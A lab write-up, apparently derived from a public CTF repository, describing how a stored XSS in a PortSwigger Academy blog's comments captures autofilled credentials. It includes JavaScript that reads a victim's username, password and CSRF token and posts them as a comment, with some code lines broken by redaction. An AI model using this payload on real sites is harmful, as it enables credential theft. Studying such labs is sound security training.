# Exploiting cross-site scripting to capture passwords

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-53F570DC97E3E153`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Cross-Site-Scripting/XSS-15/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-15/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting cross-site scripting to capture passwords! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting cross-site scripting to capture passwords! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting cross-site scripting to capture passwords and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Phases

### exploitation: Exploitation

Home page: In the home page, we can view one of those posts: And we can leave some comments. Let's test for XSS: It worked! Now, we can create a fake password box, to capture victim auto-filled password! In this payload, when one of the input boxes update, run function getPassword(), which will fetch victim's password, username, and CSRF token. Then, construct the require POST parameters and send it via POST requesto to /post/comment. Boom! We got his username and password: <REDACTED_SECRET>

Documented artifact:
Type your password here:

    Password:
    
    
    <REDACTED_SECRET>
    

    function getPassword(){
        // Capture victim's password and CSRF token
        var password = <REDACTED_SECRET>"password")[0].value;
        var username = document.getElementsByName("username")[0].value;
        var csrfToken = document.getElementsByName('csrf')[0].value;

        // Construct the require POST parameters
        var data = 'csrf=' + csrfToken + '&';
        data += 'postId=7&';
        data += 'comment=' + username + ':' + password + '&';
        data += 'name=XSS&';
        data += 'email=xss@xss.com&';
        data += 'website='

        // Send the victim's password and username
        fetch('https://0a3c00d703b03f0fc0723608004700ed.web-security-academy.net/post/comment',
            {
                method: 'POST',
                mode: 'no-cors',
                body: data
            }
        )
    };

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Cross-Site-Scripting/XSS-15/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-15/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
